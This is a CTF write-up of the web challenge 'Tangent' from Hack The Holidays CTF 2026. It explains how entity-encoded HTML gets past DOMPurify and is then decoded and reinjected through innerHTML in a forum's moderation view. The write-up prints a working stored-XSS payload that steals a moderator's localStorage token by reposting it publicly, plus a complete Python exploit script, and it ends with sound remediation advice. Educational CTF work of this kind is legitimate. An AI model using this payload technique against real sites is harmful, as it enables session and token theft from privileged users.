---
title: "Hack The Holidays CTF 2026: Tangent (Web, Stored XSS)"
description: "DOMPurify does its job, then the moderation view undoes it."
date: 2026-12-28 21:50:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, xss, stored-xss, dompurify]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Category** | Web / Stored XSS (sanitizer bypass) |
| **Difficulty** | Hard (450 pts) |
| **Platform** | WebVerse Labs |
| **Flag** | `WEBVERSE{4a5face6368f7e2c1426098566957380}` |
| **Solved By** | **0xR3v3ng3r** |

---

### Blind stored XSS through the moderation queue, defeating DOMPurify

**Overview.** Tangent is a community forum: you sign up, post rich text (bold, images, quotes, code), and trust grows as you take part. Two keywords grab a pentester's attention: "rich text" (user-supplied HTML, hence an XSS risk) and "trust grows as you take part" (a trust-level system, which implies privileged roles such as moderators and admins, prime targets).

**Reconnaissance and model.** After sign-up (`POST /api/signup`), you get a trust-level 0 account. Posts are rendered client-side and sanitized by DOMPurify (a reputable anti-XSS library, here version 3.2.4). Crucially, your first posts are held so that a moderator can review them: a new account goes through a moderation queue, and a moderator (here a bot, Mara Quill, trust 4) opens each first post to approve it. That queue is the perfect target for a blind XSS: I do not need a victim to click a link, the moderator will necessarily open my post. Listing the site scripts, three files stand out: `purify.min.js` (DOMPurify), `render.js` (normal post rendering) and `review.js`, the moderation view, the page the bot opens, which is where the flaw must be.

**The vulnerability: a double decode in the moderation view.** The normal render is safe: content goes through `DOMPurify.sanitize()`, which neutralizes `<script>` and `onerror`. But `review.js` shows an "original vs current" diff and does this:

![The vulnerable sink in review.js](/assets/img/posts/hack-the-holidays-2026/tangent/fig1_sink.png){: .shadow .rounded-10 }

```js
function toLines(cleanHtml){
  var doc = new DOMParser().parseFromString(cleanHtml, 'text/html');
  return doc.body.textContent.split('\n');   // (1) textContent DECODES entities
}
// ...
var marked = lines.map(l => base[l] ? l : '<ins class="df-add">'+l+'</ins>');
el.innerHTML = marked.join('\n');            // (2) reinjected via innerHTML, NOT re-sanitized
```

The trap is subtle. I submit my post HTML-entity-encoded: `&lt;img src=x onerror=...&gt;`. To DOMPurify this is not an `<img>` tag, it is text containing the characters `<`, `i`, `m`, so DOMPurify sees nothing dangerous and passes it through (still encoded). In `toLines()`, `DOMParser(...).body.textContent` decodes the entities: `&lt;` becomes `<` again, so the variable now holds the real string `<img src=x onerror=...>`. That string is reinjected through `innerHTML` without going back through DOMPurify, so the moderator's browser parses a real `<img>` with a real `onerror` and the code runs. This is a textbook bad re-encoding / double-decode: we sanitize one representation of the content, then manipulate another (the decoded text) that we reinject as HTML. DOMPurify is fully bypassed, and only in the moderator's browser.

**Choosing the loot: the modToken.** Reading `app.js`, when a moderator loads a page, `/api/me` returns a `modToken`, stored in `localStorage['tangent.modToken']`. That token is returned only to moderators, and it is the flag. My XSS, running in the moderator's context, can read `localStorage['tangent.modToken']`, call `/api/me`, and republish the loot into a public topic (`/c/lounge`, `/t/1`) that I can read back, no external server needed: exfiltration is "self-hosted" on the forum itself.

**Building and validating the payload.** Two constraints on the injected code: no `<` or `>` (they would be re-encoded and break the reread), and single quotes for strings (double quotes delimit the `onerror` attribute). Before firing blind, I validate the sink locally with the site's real DOMPurify 3.2.4 (reproducing sanitize, then textContent, then innerHTML in a test page): the `onerror` does fire (`fired:1`), the vector is confirmed.

![Sink validation and payload](/assets/img/posts/hack-the-holidays-2026/tangent/fig2_payload.png){: .shadow .rounded-10 }

```
&lt;img src=zz.png onerror="setTimeout(function(){
  fetch('/api/me').then(r=>r.json()).then(function(me){
    var loot='modToken='+(localStorage.getItem('tangent.modToken')||'');
    fetch('/api/posts',{method:'POST',headers:{'Content-Type':'application/json'},
      body:JSON.stringify({topicId:'1',body:loot})});
  });},2000)"&gt;
```

**Trigger and flag capture.** Submitting the post (`POST /api/posts`) returns `flagged:true`, so it enters the moderation queue. Seconds later, the Mara Quill bot opens the review, the `onerror` runs with its privileges, reads its `modToken` and republishes it into the public topic. We read the topic back:

![Flag captured through the public topic](/assets/img/posts/hack-the-holidays-2026/tangent/fig3_flag.png){: .shadow .rounded-10 }

**Flag:** `WEBVERSE{4a5face6368f7e2c1426098566957380}`

### Final exploit (A to Z)

`exploit.py` automates: sign-up, publishing the booby-trapped post, waiting for the moderator to pass, and reading the republished loot.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Tangent" (Hack The Holiday's 2026, HARD, 450 pts)
--------------------------------------------------------------------------
XSS stocke via la FILE DE MODERATION. Le forum assainit le rich-text avec
DOMPurify, mais la vue "diff" du moderateur fait : sanitize -> textContent
(qui DECODE les entites HTML) -> innerHTML (sans re-assainir). Un contenu
soumis encode en entites (`&lt;img onerror=...&gt;`) survit a DOMPurify comme
du simple texte, puis est redecode et execute dans le navigateur du moderateur.
Le payload vole alors le `modToken` (localStorage) et le republie dans un
topic public que l'on peut lire -> le modToken est le flag.

Usage : python exploit.py https://<instance>.mystery-challenges...
"""
import sys, time, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"
S = requests.Session()

def signup():
    import random, string
    u = "u" + "".join(random.choices(string.ascii_lowercase + string.digits, k=7))
    S.post(BASE + "/api/signup",
           json={"username": u, "password": "Passw0rd!123"}, timeout=20)
    return u

# Le payload s'execute dans le navigateur du moderateur (trust 4).
# Il republie butin dans /c/lounge (topic public) que l'on peut relire ensuite.
# Code sans '<' ni '>' (ils seraient re-encodes), guillemets simples.
JS = (
    "setTimeout(function(){"
    "fetch('/api/me').then(r=>r.json()).then(function(me){"
    "var loot='modToken='+(localStorage.getItem('tangent.modToken')||'')"
    "+' me='+JSON.stringify(me);"
    "fetch('/api/posts',{method:'POST',headers:{'Content-Type':'application/json'},"
    "body:JSON.stringify({topicId:'1',body:loot})});"
    "});},2000)"
)
PAYLOAD = '&lt;img src=zz.png onerror=\"' + JS.replace('"', '&quot;') + '\"&gt;'

def main():
    user = signup()
    print("[*] compte cree :", user)

    # Mon premier post (trust 0) part automatiquement en file de moderation.
    r = S.post(BASE + "/api/posts",
               json={"topicId": "1", "body": PAYLOAD}, timeout=20)
    print("[*] post malveillant :", r.status_code, r.text[:120])

    # On attend que le bot moderateur ouvre la review -> XSS -> republication.
    print("[*] attente du passage du moderateur...")
    for i in range(30):
        time.sleep(8)
        t = S.get(BASE + "/t/1", timeout=20).text
        if "modToken=" in t:
            import re
            m = re.search(r"modToken=([A-Za-z0-9{}_]+)", t)
            print("\n[+] FLAG (modToken) :", m.group(1) if m else "voir /t/1")
            return
    print("[-] pas de callback (relancer / verifier la file).")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analysis

**The attack path, end to end.** We sign up as a plain member (trust 0), which sends our first post through a moderation queue opened by a privileged bot. We publish a post whose body is an `<img onerror=...>` encoded as HTML entities: DOMPurify treats it as harmless text and lets it through, but the moderation view runs it through `textContent` (which decodes the entities) then `innerHTML` (which reinterprets it as HTML), so the `onerror` runs in the moderator's browser. That code, with the moderator's privileges, reads the `modToken` from localStorage and republishes it into a public topic we then read: the `modToken` is the flag.

**The logic behind the challenge.** The vulnerability is stored XSS (CWE-79), enabled by a very common mistake: sanitize one representation of the content, then reinject another. DOMPurify does its job on the string it is given, but the code then calls `textContent` (which decodes entities) and reinjects the result through `innerHTML`. Between "clean" and "inserted into the DOM" the content was transformed (decoded), so the sanitization no longer holds. The challenge also shows that an XSS is only as valuable as who runs it: here the trap specifically targets a privileged account (the moderator) whose browser holds a secret (`modToken`). The same-origin exfiltration (republishing in a public topic) shows that an XSS needs no external server: the site itself is the channel.

**How to fix it.** The golden rule: never reinject through `innerHTML` a string obtained from the `textContent` of already-parsed content. The moderation diff must be built with safe APIs: create nodes with `document.createTextNode()` / `.textContent` (not `.innerHTML`), or re-sanitize each fragment with DOMPurify just before insertion. Treat content as text end to end, and only allow HTML through a single, controlled, sanitized render. As defense in depth: a strict Content-Security-Policy (`script-src 'self'` without `'unsafe-inline'`, ideally no inline event handlers) would have blocked the `onerror`; keep the session cookie `HttpOnly` (already the case); and do not store a secret as sensitive as `modToken` in localStorage, readable by any script on the page, a moderation token should stay server-side, tied to the session, never exposed to JavaScript.

---

*Challenge solved by **0xR3v3ng3r***
